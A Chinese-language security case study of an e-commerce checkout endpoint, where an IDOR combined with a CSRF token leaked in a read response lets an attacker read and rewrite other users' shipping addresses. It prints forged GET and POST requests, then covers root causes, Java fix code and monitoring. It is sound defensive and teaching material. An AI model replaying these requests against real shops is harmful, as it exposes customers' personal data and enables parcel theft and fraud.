---
title: 电商隐藏JSON接口IDOR结合CSRF Token泄露实现任意地址修改案例
description: 复盘某电商平台隐藏结账接口存在 IDOR（不安全直接对象引用）漏洞，攻击者通过遍历 customer_id 越权读取任意用户地址信息，并利用响应中泄露的
  CSRF Token 绕过防护实现任意用户收货地址修改的完整攻击链。涵盖漏洞发现过程、利用链构造、CSRF Token 泄露放大危害及修复对策。
category: program-analysis
tags:
- IDOR
- CSRF Token泄露
- 电商安全
- 业务逻辑漏洞
- 越权访问
- 水平越权
- JSON接口
- 隐藏接口
- 攻击链复现
date: '2019-08-15'
updated: '2026-11-18'
---
## 概述

本页面记录一起真实漏洞挖掘案例：某电商平台在结账流程中存在一个**隐藏的 JSON 接口**（`/checkout/adv/address/view`），该接口仅校验 Cookie 中的 `ud` 参数是否存在而不验证其内容，且完全依赖 `customer_id` 参数标识用户身份，导致攻击者可遍历 `customer_id` 实现**水平越权**读取任意用户收货地址。更严重的是，接口响应中直接返回了 **CSRF Token**，攻击者利用该 Token 绕过地址编辑接口的 CSRF 保护，实现**任意用户收货地址修改**。

> **核心结论**：隐藏接口往往因开发疏忽缺乏完整鉴权逻辑，且敏感 Token 在读取接口中泄露，形成“IDOR 读取 → Token 泄露 → CSRF 绕过 → 任意写入”的完整利用链。此类漏洞在电商、金融等多接口协作业务场景中高发。

## 攻击链完整复现

### 业务背景与接口分布

该电商站点（文中代称 `redacted.com`）采用基于 Cookie 的身份认证授权机制，Cookie 包含关键字段：
```
ud=XXXXXXX; c=CUSTOMER_ID; XSSRF-TOKEN=XXXXXXXX; sessid=XXXXXXXXXX;
```

用户修改收货地址的两个入口：
1. **显性接口**：用户个人资料页面 `https://www.redacted.com/profile/address` —— 开发加固较严，未发现可利用点。
2. **隐藏 JSON 接口**：结账最后步骤 `https://www.redacted.com/checkout/adv/address/view` —— 核心漏洞点，前端不可见，需抓包/代码审计发现。

### 漏洞利用四阶段

```mermaid
flowchart LR
    A[发现隐藏JSON接口\n/checkout/adv/address/view] --> B[遍历customer_id\n越权读取地址信息]
    B --> C[响应中泄露CSRF_Token]
    C --> D[携带Token调用编辑接口\n实现任意地址修改]
```

#### 1️⃣ 接口探测与鉴权缺陷确认

- 正常请求携带完整 Cookie 访问 `/checkout/adv/address/view` 返回当前用户地址列表。
- **关键发现**：省略 `sessid` 和 `XSSRF-TOKEN` 后，服务器仍视为合法请求并返回数据。
- 仅校验 `ud` 参数**存在性**，不校验**有效性/归属性**。
- `customer_id`（即 Cookie 中的 `c` 参数）直接作为查询标识，**无会话绑定校验**。

#### 2️⃣ IDOR 越权读取（水平越权）

攻击者构造请求：
```http
GET /checkout/adv/address/view HTTP/1.1
Host: www.redacted.com
Cookie: ud=anything; c=VICTIM_CUSTOMER_ID
```
- 将 `c` 修改为目标受害者的 `customer_id`（可通过遍历、推测、其他泄露接口获取）。
- 服务器直接返回受害者的完整地址信息（姓名、电话、详细地址、默认标记等）。
- **响应示例**（JSON 格式）：
```json
{
  "addresses": [
    {
      "id": "12345",
      "firstName": "John",
      "lastName": "Doe",
      "phone": "13800138000",
      "addressLine1": "某市某区某街道123号",
      "city": "北京",
      "postalCode": "100000",
      "country": "CN",
      "isDefault": true,
      "csrf_token": "a1b2c3d4e5f6g7h8"  // 关键泄露点
    }
  ]
}
```

#### 3️⃣ CSRF Token 泄露放大危害

- 地址编辑/更新功能（`/checkout/adv/address/edit` 或类似）通过 **POST 请求体携带 `csrf_token`** 进行校验，而非 Cookie。
- 读取接口将本应仅用于写入操作的 CSRF Token 直接回显，导致攻击者获取受害者的有效 Token。

#### 4️⃣ 任意地址修改（IDOR + CSRF Bypass → 写入越权）

攻击者构造恶意 POST 请求：
```http
POST /checkout/adv/address/edit HTTP/1.1
Host: www.redacted.com
Cookie: ud=anything; c=VICTIM_CUSTOMER_ID
Content-Type: application/json

{
  "addressId": "12345",
  "firstName": "Attacker",
  "lastName": "Controlled",
  "phone": "13900000000",
  "addressLine1": "恶意收货地址，用于拦截货物/诈骗",
  "city": "上海",
  "postalCode": "200000",
  "country": "CN",
  "csrf_token": "a1b2c3d4e5f6g7h8"  // 从读取接口获取
}
```
- 服务器校验 `csrf_token` 通过，更新受害者地址记录。
- **后果**：攻击者可将受害者后续订单商品重定向至自身地址，或配合社工话术实施“换货/退款/售后”精准诈骗。

## 漏洞成因深度剖析

| 维度 | 说明 |
|------|------|
| **根因分类** | CWE-639 (IDOR) + CWE-352 (CSRF) + CWE-200 (敏感信息泄露) |
| **代码层面** | 1. Controller 直接使用请求参数 `customer_id` 查询数据库，未校验 `当前会话用户ID == 请求customer_id`<br>2. 读取接口序列化返回领域对象时，未过滤 `csrf_token` 等内部凭证字段<br>3. 编辑接口仅校验 `csrf_token` 有效性，未二次校验资源归属 |
| **架构层面** | 1. 隐藏接口缺乏统一权限拦截器（如 Spring `@PreAuthorize`、Laravel Policy）保护<br>2. CSRF Token 生成与校验逻辑分离，读取接口误将写入凭证暴露<br>3. 会话标识 `ud` 仅做存在性检查，未绑定用户身份 |
| **业务层面** | 结账流程多接口协作（查看→编辑→保存），开发重功能轻鉴权，隐藏接口易成盲区 |
| **检测盲区** | 1. 自动化扫描器难触发需登录态+特定业务流程的隐藏接口<br>2. WAF 规则难覆盖业务逻辑层面的越权+Token泄露组合<br>3. 日志缺乏“同一会话短时遍历 customer_id + 后续写入操作”关联分析 |

> **同类缺陷模式**：见 [[xd-security-logic-vulnerability-notes-day33-36#水平越权与垂直越权|水平/垂直越权检测方法论]]、[[logic-vulnerability-password-reset-audit#越权绑定修改绑定|密码重置越权绑定]]、[[api-business-logic-phone-enumeration|注册校验接口手机号枚举]]。

## 修复与防御对策

### 代码层强制访问控制（核心修复）

```java
// 伪代码：Spring Boot 统一鉴权切面示例
@GetMapping("/checkout/adv/address/view")
public Result<List<AddressVO>> listAddresses(@RequestParam(required = false) Long customerId) {
    Long currentUserId = SecurityContextHolder.getCurrentUserId(); // 从会话/Token 解析
    // 1. 若未传 customerId 或传值非当前用户，强制纠正为当前用户
    Long targetUserId = (customerId != null && customerId.equals(currentUserId)) ? customerId : currentUserId;
    // 2. 服务层再次校验归属
    List<Address> addresses = addressService.listByUserId(targetUserId);
    // 3. 响应 DTO 转换时显式排除 csrf_token 等敏感字段
    return Result.success(addressConverter.toVOList(addresses));
}

@PostMapping("/checkout/adv/address/edit")
public Result<Void> editAddress(@RequestBody AddressEditDTO dto) {
    Long currentUserId = SecurityContextHolder.getCurrentUserId();
    Address address = addressService.getById(dto.getAddressId());
    // 关键：双重校验 Token + 归属
    if (!csrfTokenService.validate(dto.getCsrfToken(), currentUserId)) {
        throw new InvalidCsrfTokenException();
    }
    if (!address.getUserId().equals(currentUserId)) {
        throw new AccessDeniedException("无权修改该地址");
    }
    addressService.update(dto);
    return Result.success();
}
```

- **原则**：所有资源操作接口必须在服务端校验“资源归属主体 == 当前认证主体”，不可依赖前端隐藏参数或仅校验 Token。
- **统一框架**：引入 Sa-Token、Casbin、Spring Security ACL 等集中式权限模型，避免分散在各 Controller 导致漏改。

### CSRF Token 管理规范

| 问题 | 修正措施 |
|------|----------|
| 读取接口泄露写入 Token | **读取接口绝不返回 CSRF Token**；Token 仅通过专用端点（如 `/api/csrf-token`）或页面渲染时植入，且绑定会话、单次/短时效 |
| Token 校验与归属校验分离 | **合并校验**：先验证 Token 有效性并解析出用户身份，再校验资源归属，形成原子操作 |
| 无状态 Token 可被重放 | 引入 **SameSite=Strict/Lax Cookie**、**双重提交模式**（Header+Body）、或 **HMAC 签名绑定请求上下文**（URL、Method、Body Hash） |

### 业务标识符去可预测化与隐藏接口治理

| 策略 | 适用场景 |
|------|----------|
| UUID / Snowflake ID 替代自增数字 ID | 订单号、用户ID、地址ID、单据号等外部暴露标识 |
| HMAC-SHA256(key, resourceId) 作为外部引用 ID | 需保持数字特性的场景，验证时重新计算校验 |
| 引用令牌 | 邮件/短信跳转、分享页、第三方回调，一次性/有时效/绑定会话 |
| **隐藏接口清单化管理** | 定期梳理所有非前端直链接口（API、AJAX、WebHook），纳入权限扫描、代码审计、红队测试范围 |

### 纵深监测与应急响应

| 层级 | 措施 | 参考工具/规范 |
|------|------|---------------|
| **网关/WAF** | 限制单用户/IP 分钟级访问隐藏接口频次；识别连续数字遍历 `customer_id` 模式 | ModSecurity 自定义规则、OpenResty Lua 阶段限流 |
| **应用层** | 关键写入接口强制二次鉴权（短信/支付密码/设备指纹）；审计日志记录 `userId, resourceId, operation, UA, IP, csrfTokenHash` | [[xd-security-incident-response-notes|应急响应日志审计规范]] |
| **数据层** | PII 字段加密存储（AES-GCM/SM4）；脱敏回显（手机中四位、地址模糊化） | [[api-business-logic-phone-enumeration#脱敏回显|脱敏回显最佳实践]] |
| **事后溯源** | 1. 检索访问日志中隐藏接口高频 IP/UA/Referer<br>2. 关联写入操作日志定位攻击会话<br>3. 统计受影响用户数、字段敏感度，依法通报<br>4. 灰度发布修复版，运行自动化 IDOR 扫描（Burp Autorize、AuthCheck）复测 | [[threat-attribution-tracing-techniques|威胁溯源技术体系]]、[[security-incident-response-webshell-case-study|Webshell 应急响应六阶段流程]] |

## 关联知识页面交叉引用

| 页面 | 关联点 |
|------|--------|
| [[xd-security-logic-vulnerability-notes-day33-36]] | IDOR/水平越权/垂直越权核心定义、Burp Autorize/AuthCheck 实战检测工具链 |
| [[logic-vulnerability-password-reset-audit]] | 逻辑漏洞六大模式中的“越权绑定/修改绑定”、代码级成因与修复 |
| [[api-business-logic-phone-enumeration]] | 注册/登录/找回接口配合脱敏回显的枚举攻击面与修复 |
| [[cookie-security-fundamentals]] | Cookie 结构、SameSite、HttpOnly、Secure 等属性对会话劫持/CSRF 的缓解作用 |
| [[csrf-ssrf-rce-notes-day29-30]] | CSRF 原理、Pikachu 靶场 GET/POST 型实战、社工诱导嵌入恶意表单自动提交攻击链 |
| [[supply-chain-attack-fundamentals]] | 隐藏接口常由第三方支付/物流 SDK 引入，供应链组件权限边界模糊风险 |
| [[ecommerce-idor-pii-leakage-case-study]] | 同类电商 IDOR 导致 PII 批量泄露进而引发精准诈骗的完整攻击链对比 |
| [[301-zai-lushang-wechat-archive-201508-202208]] | 文章来源归档索引，含 301在路上更多电商安全、业务逻辑漏洞历史文章 |

## 结语

本案例揭示了**“隐藏接口鉴权缺失 + 敏感凭证误回显”**这一经典组合拳如何将低危 IDOR 放大为高危任意写入漏洞。电商、金融、物流等多接口协作业务系统中，隐藏 JSON 接口、内部 RPC 接口、WebHook 回调接口均面临同类风险。防御的关键在于：

1. **架构层**：统一权限模型守住资源访问入口，消除“开发自行判断”的随意性。
2. **数据层**：响应 DTO 显式定义输出字段，杜绝领域对象直接序列化泄露内部凭证。
3. **流程层**：CSRF Token 仅用于写入、绑定会话、单次使用、不出现在读取响应中。
4. **运营层**：隐藏接口纳入资产清单，定期自动化扫描 + 红队实战复测，形成闭环。

> **一句话摘要**：IDOR 不是终点，Token 泄露才是放大器；堵住“读取接口吐写入凭证”，需从“代码强校验、DTO 白名单、Token 单向流、日志可溯源”四个维度同时发力。

## 来源

- 301在路上微信公众号归档文章《web漏洞挖掘tips 210813-210819》
- 原文链接：http://mp.weixin.qq.com/s?__biz=MzU4OTk0NDMzOA==&mid=2247483870&idx=1&sn=65ae935b16df4e6e28de2fd04b2124a9
- [3072-201906-202301_10](../sources/3072-201906-202301_10.md)
